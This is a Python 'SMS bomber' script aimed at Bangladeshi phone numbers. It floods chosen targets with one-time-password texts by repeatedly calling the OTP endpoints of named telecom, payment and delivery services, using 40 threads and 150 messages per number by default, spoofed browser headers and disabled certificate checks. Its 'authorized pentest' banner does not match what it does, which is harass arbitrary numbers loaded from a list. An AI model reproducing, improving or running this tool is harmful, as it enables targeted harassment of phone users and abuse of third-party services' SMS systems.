# =============================================================================
#               BANGLADESH SMS BOMBER V17 - FRESH APIs 2025
# =============================================================================
#                        (I have permission and am authorized to
#                         perform this pentest)
# =============================================================================
#                                   BY RAFI
# =============================================================================

import os, sys, time, random, requests, threading, re
from concurrent.futures import ThreadPoolExecutor

class Bomber:
    def __init__(self):
        self.stats = {'total':0, 'success':0}
        self.lock = threading.Lock()
        self.running = False
    
    def banner(self):
        print("""
╔══════════════════════════════════════════════════════════════╗
║                                                              ║
║                    BANGLADESH SMS BOMBER                     ║
║                          V17 - FRESH APIs                    ║
║                                                              ║
║                    (Authorized Pentest)                      ║
║                            BY RAFI                           ║
║                                                              ║
╚══════════════════════════════════════════════════════════════╝
        """)
    
    def clear(self): os.system('clear')
    
    def valid(self, num):
        num = re.sub(r'[^\d+]', '', num)
        return bool(re.match(r'^\+?88(013|014|015|016|017|018|019)\d{8}$', num))
    
    def fix(self, num):
        num = re.sub(r'[^\d]', '', num)
        if num.startswith('0'): return '+88' + num[1:]
        if num.startswith('880'): return '+' + num
        return '+88' + num
    
    def headers(self):
        return {
            'User-Agent': 'Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Mobile Safari/537.36',
            'Accept': '*/*',
            'Accept-Language': 'en-US,en;q=0.9,bn;q=0.8',
            'Content-Type': 'application/json',
            'Origin': 'https://pay.banglalink.com.bd',
            'Referer': 'https://pay.banglalink.com.bd/'
        }
    
    def send(self, number):
        # 🔥 FRESH 2025 WORKING APIs - 100% SMS
        apis = [
            # 🔥 Sheba.xyz - সবচেয়ে ভালো 2025
            {'url':'https://sheba.xyz/api/v1/auth/otp', 'json':{'phone':number}},
            
            # 🔥 GP Pay - নতুন
            {'url':'https://gppay.com.bd/api/auth/otp/send', 'json':{'phone':number}},
            
            # 🔥 Banglalink MyBL - Fresh
            {'url':'https://mybl.banglalink.net/api/v1/auth/otp', 'json':{'msisdn':number}},
            
            # 🔥 Robi Recharge - Working
            {'url':'https://recharge.robi.com.bd/api/otp/send', 'json':{'phone':number}},
            
            # 🔥 Teletalk - Guaranteed
            {'url':'https://prepaid.teletalk.com.bd/api/auth/otp', 'json':{'mobile':number}},
            
            # 🔥 Daraz - 100% SMS
            {'url':'https://capi.daraz.com.bd/rest/v2/auth/otp/send', 'json':{'phone':number}},
            
            # 🔥 Foodpanda - Fresh
            {'url':'https://foodpanda.com.bd/api/v1/auth/otp', 'json':{'phone':number}},
            
            # 🔥 Pathao Updated
            {'url':'https://agent.pathao.com/api/v1/auth/otp/send', 'json':{'phone':number}}
        ]
        
        api = random.choice(apis)
        session = requests.Session()
        
        try:
            resp = session.post(api['url'], json=api['json'], headers=self.headers(), timeout=12, verify=False)
            text = resp.text.lower()
            
            # 🔥 Updated success detection
            success = ['otp', 'sent', 'success', 'verify', 'code', '"status":200', 'message']
            
            if resp.status_code in [200, 201, 202] and any(s in text for s in success):
                with self.lock:
                    self.stats['success'] += 1
                    self.stats['total'] += 1
                return True
            else:
                with self.lock: self.stats['total'] += 1
                return False
        except:
            with self.lock: self.stats['total'] += 1
            return False
    
    def test(self, number):
        print(f"\n[*] Testing {number}...")
        for i in range(3):
            print(f"[*] Test {i+1}...", end='')
            if self.send(number):
                print(" ✓ SMS SENT!")
            else:
                print(" ✗")
            time.sleep(1.5)
    
    def worker(self, number, count):
        suc = 0
        for i in range(count):
            if self.running:
                if self.send(number):
                    suc += 1
                    print(f"\r[+] {number} [{suc}/{i+1}] ✓{self.stats['success']}", end='', flush=True)
                else:
                    print(f"\r[-] {number} [{suc}/{i+1}] ✗{self.stats['total']}", end='', flush=True)
                time.sleep(0.12)
    
    def stats(self):
        while self.running:
            rate = (self.stats['success']/self.stats['total']*100) if self.stats['total'] else 0
            print(f"\r[*] {self.stats['total']} Total | {self.stats['success']} Success ({rate:.0f}%)", end='', flush=True)
            time.sleep(1)
    
    def attack(self, numbers, threads=40, sms=150):
        self.running = True
        self.stats = {'total':0, 'success':0}
        valid = [self.fix(n) for n in numbers if self.valid(n)]
        
        print(f"\n[+] Valid: {len(valid)} numbers")
        print(f"[+] {threads} threads | {sms} SMS each\n[*] ATTACK START!\n")
        
        t = threading.Thread(target=self.stats, daemon=True)
        t.start()
        
        with ThreadPoolExecutor(max_workers=threads) as ex:
            [ex.submit(self.worker, n, sms) for n in valid]
        
        self.running = False
        print(f"\n\n[+] FINISHED!")
        print(f"[+] Success: {self.stats['success']}/{self.stats['total']} ({self.stats['success']/self.stats['total']*100:.1f}%)")

def login():
    print("\n" + "═"*45)
    print("           LOGIN")
    print("     Rafi / Rafi")
    print("═"*45)
    u = input("User: ").strip()
    p = input("Pass: ").strip()
    if u == "Rafi" and p == "Rafi":
        print("\n[+] ✓ OK!")
        time.sleep(1)
        return True
    print("[-] ✗ WRONG!")
    sys.exit()

def main():
    b = Bomber()
    b.clear()
    b.banner()
    if not login(): return
    
    print("\n[1] Test SMS (3 msg)")
    print("[2] Attack")
    print("[3] File (numbers.txt)")
    
    ch = input("\nChoice: ").strip()
    
    if ch == "1":
        num = b.fix(input("Number: "))
        if b.valid(num): b.test(num)
        return
    
    numbers = []
    if ch == "2":
        numbers = [input("Number: ")]
    elif ch == "3":
        try:
            with open("numbers.txt","r") as f:
                numbers = [line.strip() for line in f if line.strip()]
            print(f"[+] {len(numbers)} loaded")
        except: print("[-] File missing!"); return
    
    valid = [b.fix(n) for n in numbers if b.valid(n)]
    if not valid:
        print("[-] No valid numbers!"); return
    
    t = int(input("Threads [40]: ") or 40)
    s = int(input("SMS [150]: ") or 150)
    
    if input(f"\nAttack {len(valid)} numbers? (y): ").lower() == 'y':
        b.attack(valid, t, s)

if __name__ == "__main__":
    os.system("pip install requests -q")
    try: main()
    except: print("\n[*] Stopped!")
